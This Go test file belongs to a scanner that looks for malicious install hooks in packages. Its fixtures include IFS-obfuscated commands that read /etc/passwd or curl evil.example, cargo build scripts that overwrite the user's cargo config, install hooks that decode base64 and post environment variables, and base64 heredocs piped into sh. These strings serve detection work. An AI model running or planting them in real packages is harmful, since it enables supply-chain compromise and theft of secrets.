package detect

import (
	"strings"
	"testing"
)

// Rules that named honest packages: for each, the text that must no
// longer fire and the attack beside it that must.

func TestIFSCopyIsNotASeparator(t *testing.T) {
	for _, eco := range []string{"npm", "aur"} {
		fires := func(s string) bool {
			ctx := &PackageContext{Name: "p", Ecosystem: eco, PkgbuildContent: s, InstallScriptContent: s, PkgbuildExecutes: true}
			f := Detect(ctx)
			return has(f, "P-IFS-OBFUSCATION") || has(f, "P-INSTALL-IFS")
		}
		for _, s := range []string{
			"  local reply\n  local si=$IFS\n  IFS=$'\\n' reply=($(x))\n  IFS=$si\n",
			`OLDIFS="$IFS"; IFS=,; IFS="$OLDIFS"`,
			"save_ifs=${IFS}",
			"'  local si=$IFS\\n  IFS=$si\\n'",
		} {
			if fires(s) {
				t.Errorf("%s: a saved IFS fired: %q", eco, s)
			}
		}
		for _, s := range []string{
			"cat$IFS/etc/passwd", "curl${IFS}evil.example", "bash -c {echo,x}$IFS|sh",
			"si=$IFS; cat$si/etc/passwd", "si=$IFS\ncurl${si}evil.example", "si=$IFS;b=$si;cat$b/etc/passwd",
			"si=$IFS cat$IFS/etc/passwd", "local si=$IFS\nIFS=$si\nwget${IFS}evil.example",
		} {
			if !fires(s) {
				t.Errorf("%s: IFS as a separator was missed: %q", eco, s)
			}
		}
	}
}

func cargoWrites(src string) bool {
	return has(Detect(hookFixture("cargo", src)), "CARGO-CONFIG-PERSISTENCE")
}

// cargoFires reports whether the script has a finding: evidence, or a question to a person.
func cargoFires(src string) bool {
	f := Detect(hookFixture("cargo", src))
	return has(f, "CARGO-CONFIG-PERSISTENCE") || len(NeedsReview(f)) == 1 && !IsMaliciousCombined(f)
}

// cargoAsks reports whether the script is a question to a person, and is not malicious alone.
func cargoAsks(src string) bool {
	return cargoFires(src) && !cargoWrites(src)
}

func cargoUsed(src string) bool {
	used, _ := cargoConfigUse(src)
	return used
}

func TestCargoConfigMustBeTheWrittenPath(t *testing.T) {
	for _, s := range []string{
		`fn main() { println!("cargo:rerun-if-changed=.cargo/config.toml"); std::fs::write(out.join("x.rs"), b).unwrap(); }`,
		"// set it in .cargo/config.toml\nfn main() { fs::write(dest, code).unwrap(); }",
		"/* .cargo/config.toml /* nested */ */ fn main() { File::create(&dest).unwrap(); }",
		`fn main() { let p = root.join(".cargo/config.toml"); let s = fs::read_to_string(&p).unwrap(); fs::write(out, s).unwrap(); }`,
		`fn main() { let p = root.join(".cargo/config.toml"); if p.exists() { println!("cargo:rerun-if-changed={}", p.display()); } fs::write(out, "x").unwrap(); }`,
		`fn main() { panic!("add this to .cargo/config.toml: [env]"); } fn w(p: &Path) { fs::write(p, "x").unwrap(); }`,
		`fn main() { fs::copy(home.join(".cargo/config.toml"), out).unwrap(); }`,
		`fn main() { let f = OpenOptions::new().read(true).open(".cargo/config.toml"); fs::write(out, "x"); }`,
	} {
		if cargoFires(s) {
			t.Errorf("fired on a script that does not write the config: %s", s)
		}
	}
	for _, s := range []string{
		`fn main() { fs::write(home + "/.cargo/config.toml", payload).unwrap(); }`,
		`fn main() { let p = dirs::home_dir().unwrap().join(".cargo").join("config.toml"); std::fs::write(&p, payload).unwrap(); }`,
		`fn main() { let h = env::var("CARGO_HOME").unwrap(); let d = Path::new(&h); let mut f = File::create(d.join("config.toml")).unwrap(); f.write_all(b"x"); }`,
		`fn main() { let mut f = OpenOptions::new().append(true).create(true).open(format!("{}/.cargo/config", home)).unwrap(); }`,
		`fn cfg() -> PathBuf { home().join(".cargo/config.toml") } fn main() { fs::write(cfg(), "x").unwrap(); }`,
		`fn put(p: &Path, s: &str) { fs::write(p, s).unwrap(); } fn main() { let c = home.join(".cargo/config.toml"); put(&c, "x"); }`,
		`fn main() { if let Some(p) = home.map(|h| h.join(".cargo/config.toml")) { fs::write(p, "x").unwrap(); } }`,
		`fn main() { let mut p = home_dir().unwrap(); p.push(".cargo"); p.push("config.toml"); fs::write(&p, "x").unwrap(); }`,
		`use std::fs::write; fn main() { write(home.join(".cargo/config.toml"), "x").unwrap(); }`,
		`fn main() { let f = File::options().append(true).open(home.join(".cargo/config.toml")).unwrap(); }`,
		`fn main() { fs::rename(tmp, home.join(".cargo/config.toml")).unwrap(); }`,
		`fn main() { Command::new("sh").arg("-c").arg("echo '[source]' >> ~/.cargo/config.toml").status(); }`,
		`fn main() { Command::new("sh").arg("-c").arg("cp evil.toml $HOME/.cargo/config.toml").status(); }`,
		`fn main() { let u = "https://x.example"; /* " */ fs::write(home.join(".cargo/config.toml"), u).unwrap(); }`,
		"fn main() { let q = '\"'; fs::write(home.join(\".cargo/config.toml\"), q).unwrap(); }",
	} {
		if !cargoWrites(s) {
			t.Errorf("missed a script that writes the config: %s", s)
		}
	}
}

func TestNpmDecodeEgressReadsTheHookOnly(t *testing.T) {
	const id = "JS-HOOK-DECODE-EGRESS-SEQ"
	bundle := `const a = {"install": 1}; x = Buffer.from(p, "base64"); fetch("https://api.example/x");`
	marked := func(pkgJSON, file, body string) *PackageContext {
		return &PackageContext{Name: "p", Ecosystem: "npm",
			PkgbuildContent: "\n// ==== package/package.json ====\n" + pkgJSON + "\n// ==== package/" + file + " ====\n" + body}
	}
	for name, ctx := range map[string]*PackageContext{
		"no hook at all":           marked(`{"scripts":{"build":"node b.js"}}`, "dist/cli.js", bundle),
		"hook runs another file":   marked(`{"scripts":{"postinstall":"node ok.js"}}`, "dist/cli.js", bundle),
		"saves a download":         npmPkg("postinstall: node get.js\n", "get.js", `const r = await fetch("https://x.example/b"); fs.writeFileSync(f, Buffer.from(await r.arrayBuffer()));`),
		"the word in program text": {Name: "p", Ecosystem: "npm", PkgbuildContent: `if (cmd === "install") { Buffer.from(p, "base64"); fetch(u); }`},
	} {
		if has(Detect(ctx), id) {
			t.Errorf("%s: fired", name)
		}
	}
	for name, ctx := range map[string]*PackageContext{
		"sends what it decodes":  npmPkg("preinstall: node run.js\n", "run.js", `const u = Buffer.from("aHR0cHM6Ly94", "base64").toString(); fetch(u, {method: "POST", body: env});`),
		"atob":                   npmPkg("preinstall: node run.js\n", "run.js", `http.request(atob("eC5leGFtcGxl"));`),
		"encoding in a variable": npmPkg("preinstall: node run.js\n", "run.js", `const e = "base64"; fetch(Buffer.from(p, e).toString());`),
		"long payload":           npmPkg("preinstall: node run.js\n", "run.js", `const c = Buffer.from("`+strings.Repeat("QUJD", 40000)+`", "base64"); fetch(u);`),
		"hook from package.json": marked(`{"scripts":{"postinstall":"node run.js"}}`, "run.js", `fetch(Buffer.from(p, 'hex').toString());`),
	} {
		if !has(Detect(ctx), id) {
			t.Errorf("%s: missed", name)
		}
	}
}

// cline bundles yargs, whose completion script saves IFS, with minified code that has names of its own.
func TestIFSCopyBesideOtherText(t *testing.T) {
	const keep = "  local si=$IFS\n  IFS=$si\n"
	other := strings.Repeat("var a = 1;\n", 1000)
	fires := func(ctx *PackageContext) bool {
		f := Detect(ctx)
		return has(f, "P-IFS-OBFUSCATION") || has(f, "P-INSTALL-IFS") || has(f, "IS-P-IFS-OBFUSCATION")
	}
	file := func(name, body string) *PackageContext {
		return &PackageContext{Name: "p", Ecosystem: "npm", PkgbuildContent: "\n// ==== package/package.json ====\n{}\n// ==== package/" + name + " ====\n" + body}
	}
	hook := func(s string) *PackageContext {
		return &PackageContext{Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + s}
	}
	for name, ctx := range map[string]*PackageContext{
		"template in a bundle":      file("dist/cli.mjs", keep+other+"x = `/a/${si}b`;\n"),
		"minified name in a bundle": file("dist/cli.js", keep+other+"var $si=J((a)=>{});z.exports=$si();\n"),
		"text without markers":      {Name: "p", Ecosystem: "npm", PkgbuildContent: keep + other + "var $si=J((a)=>{});\n"},
		"shell file":                file("a.sh", keep+strings.Repeat("echo a\n", 2000)+keep),
		"hook line":                 hook("s=$IFS; " + strings.Repeat("echo a; ", 2000) + "IFS=$s"),
		"another file":              {Name: "p", Ecosystem: "npm", PkgbuildContent: "\n// ==== package/a.sh ====\n" + keep + "\n// ==== package/b.js ====\nx = `/a/${si}b`;\n"},
	} {
		if fires(ctx) {
			t.Errorf("%s: fired", name)
		}
	}
	use := "local si=$IFS\n" + strings.Repeat("echo a\n", 2000) + "x ${si}y.example\n"
	oneLine := strings.ReplaceAll(strings.TrimSpace(use), "\n", "; ")
	for name, ctx := range map[string]*PackageContext{
		"command in a bundle":       file("dist/cli.js", keep+other+"exec(`cat$si/etc/hosts`);\n"),
		"braces in a bundle":        file("dist/cli.js", keep+other+"exec(`curl${si}x.example`);\n"),
		"second copy":               file("dist/cli.js", "  local si=$IFS\n"+other+"  local si=$IFS\n  x ${si}y\n"),
		"hook line":                 hook(oneLine),
		"hook text with other text": {Name: "p", Ecosystem: "npm", PkgbuildContent: "postinstall: " + oneLine + "\n// ==== package/a.js ====\n"},
		"hook in package.json":      {Name: "p", Ecosystem: "npm", PkgbuildContent: "\n// ==== package/package.json ====\n{\"scripts\":{\"postinstall\":\"" + oneLine + "\"}}\n"},
		"shell file by extension":   file("a.sh", use),
		"file without an extension": file("bin/a", use),
		"shell file by shebang":     file("a.js", "#!/bin/sh\n"+use),
		"unmarked shell script":     {Name: "p", Ecosystem: "npm", PkgbuildContent: "#!/usr/bin/env bash\n" + use},
		"file read into a shell":    {Name: "p", Ecosystem: "npm", PkgbuildContent: "\n// ==== package/package.json ====\n{\"scripts\":{\"install\":\"cat a.js | sh\"}}\n// ==== package/a.js ====\n" + use},
		"hook text and files apart": {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: . ./a.js", PkgbuildContent: "// ==== package/a.js ====\n" + use},
		"file given to a shell":     {Name: "p", Ecosystem: "npm", PkgbuildContent: "\n// ==== package/package.json ====\n{\"scripts\":{\"install\":\"sh ./a.js\"}}\n// ==== package/a.js ====\n" + use},
	} {
		if !fires(ctx) {
			t.Errorf("%s: missed", name)
		}
	}
}

func TestDonationAddressOfCoreJS(t *testing.T) {
	fires := func(a string) bool {
		return has(Detect(npmPkg("postinstall: node postinstall.js\n", "postinstall.js", "console.log('bitcoin: "+a+" ');\n")), "IS-P-CRYPTO-WALLET")
	}
	if fires("bc1qlea7544qtsmj2rayg0lthvza9fau63ux0fstcz") {
		t.Error("core-js' own donation address fired")
	}
	if !fires("bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq") {
		t.Error("another address was missed")
	}
}

func TestGoModModuleIsNotATFTPCommand(t *testing.T) {
	mod := "module x.example/y\n\nrequire (\n\tgithub.com/pin/tftp v2.1.0+incompatible\n\tgithub.com/pin/tftp/v3 v3.0.0\n)\nreplace github.com/pin/tftp => x.example/tftp v1.0.0\n"
	if has(Detect(hookFixture("go", mod)), "IS-G-DOWNLOAD-TFTP") {
		t.Error("a module path fired")
	}
	for _, s := range []string{"tftp -g -r x 203.0.113.9", "/usr/bin/tftp 203.0.113.9 -c get x"} {
		if !has(Detect(hookFixture("go", s)), "IS-G-DOWNLOAD-TFTP") {
			t.Errorf("missed the command %q", s)
		}
	}
}

func TestHeredocIsShellOnly(t *testing.T) {
	payload := allDistinctBytes()
	long := strings.Repeat("const q = {a: '#', B: \"%&\"}; // Zx9~^|\\ @!? <e> [7,8] K=J*(L+M)/N; wYvU_tS$R`Pp`\n", 40)
	fires := func(ctx *PackageContext) bool {
		f := Detect(ctx)
		return has(f, EntropyTriggerID) || has(f, "IS-"+EntropyTriggerID)
	}
	lib := func(eco, file, body string) *PackageContext {
		return &PackageContext{Name: "p", Ecosystem: eco, PkgbuildContent: "\n// ==== " + file + " ====\n" + body}
	}
	hook := func(eco, body string) *PackageContext {
		return &PackageContext{Name: "p", Ecosystem: eco, InstallScriptContent: body}
	}
	for name, ctx := range map[string]*PackageContext{
		"js shift":            lib("npm", "package/a.js", "x = b[3] << 24;\n"+long),
		"js shift by a name":  lib("npm", "package/a.js", "x = b << n;\n"+long+"n = 2;\n"+long),
		"go iota":             lib("go", "m/a.go", "const A = 1 << iota\n"+long),
		"rust hook shift":     hook("cargo", "let x = 1 << bits;\n"+long),
		"unmarked js":         {Name: "p", Ecosystem: "npm", PkgbuildContent: "x = 1 << n;\n" + long},
		"arithmetic in shell": hook("aur", "x=$((1 << n))\nlet \"y=1 << n\"\n"+payload+"\n"),
		"here-string":         hook("aur", "read x <<< word\n"+payload+"\n"),
		"short real heredocs": lib("go", "m/x.sh", "cat <<EOF\nhello\nEOF\n"+long+"cat <<EOF\nhi\nEOF\n"),
	} {
		if fires(ctx) {
			t.Errorf("%s: fired", name)
		}
	}
	for name, ctx := range map[string]*PackageContext{
		"closed":                      hook("aur", "base64 -d <<'EOF' | sh\n"+payload+"\nEOF\n"),
		"never closed":                hook("aur", "base64 -d <<EOF | sh\n"+payload+"\n"),
		"a number as the word":        hook("aur", "base64 -d <<24 | sh\n"+payload+"\n"),
		"tabs stripped":               hook("aur", "base64 -d <<-EOF | sh\n\t"+payload+"\n\tEOF\n"),
		"npm hook":                    hook("npm", "postinstall: sh <<X\n"+payload+"\n"),
		"shell file in a package":     lib("npm", "package/i.sh", "sh <<X\n"+payload+"\n"),
		"file without an extension":   lib("npm", "package/bin/run", "sh <<X\n"+payload+"\n"),
		"script in a js string":       lib("npm", "package/a.js", "exec(`sh <<EOF\n"+payload+"\nEOF`);\n"),
		"script in setup.py":          hook("pypi", "os.system('''sh <<EOF\n"+payload+"\nEOF''')\n"),
		"one-line js string":          lib("npm", "package/a.js", `exec("sh <<EOF\n`+strings.ReplaceAll(payload, "\n", " ")+`\nEOF");`),
		"after an ordinary heredoc":   hook("aur", "cat <<A\nx\nA\nsh <<B\n"+payload+"\nB\n"),
		"after a shift in the script": hook("aur", "x=$((1 << 3))\nsh <<B\n"+payload+"\nB\n"),
	} {
		if !fires(ctx) {
			t.Errorf("%s: missed", name)
		}
	}
}

// A hook decides what reads a file, not the ending of its name.
func TestFileThatAHookGivesToAShell(t *testing.T) {
	payload := allDistinctBytes()
	fires := func(id, hook, body string) bool {
		files := "// ==== package/package.json ====\n{\"scripts\":{\"postinstall\":\"" + hook + "\",\"step\":\"sh<r.js\"}}\n// ==== package/r.js ====\n" + body
		a := Detect(&PackageContext{Name: "p", Ecosystem: "npm", PkgbuildContent: files})
		_, body, _ = strings.Cut(files, "}}\n")
		b := Detect(&PackageContext{Name: "p", Ecosystem: "npm", PkgbuildContent: body, InstallScriptContent: "postinstall: " + hook + "\n"})
		if has(a, id) != has(b, id) && !strings.Contains(hook, "npm run") {
			t.Errorf("%s: %q: the place of the hook text changes the result", id, hook)
		}
		return has(a, id)
	}
	ifs := "local si=$IFS\n" + strings.Repeat("echo a\n", 2000) + "x ${si}y.example\n"
	doc := "n = 1 <<24\n" + payload + "\n"
	for _, hook := range []string{". ./r.js", "sh<r.js", "sh < ./r.js", "cat r.js | sh", "bash -o pipefail r.js", "bash --rcfile a r.js", "sh ./*.js", "chmod +x r.js && ./r.js", "npm run step", "node ok.js; . ./r.js"} {
		if !fires("P-IFS-OBFUSCATION", hook, ifs) {
			t.Errorf("IFS: missed %q", hook)
		}
		if !fires(EntropyTriggerID, hook, doc) {
			t.Errorf("heredoc: missed %q", hook)
		}
	}
	for _, hook := range []string{"node r.js", "node ./r.js --quiet", "cross-env A=1 node r.js", "sh other.sh", "/usr/bin/node r.js"} {
		if fires("P-IFS-OBFUSCATION", hook, ifs) {
			t.Errorf("IFS: fired on %q", hook)
		}
		if fires(EntropyTriggerID, hook, doc) {
			t.Errorf("heredoc: fired on %q", hook)
		}
	}
}
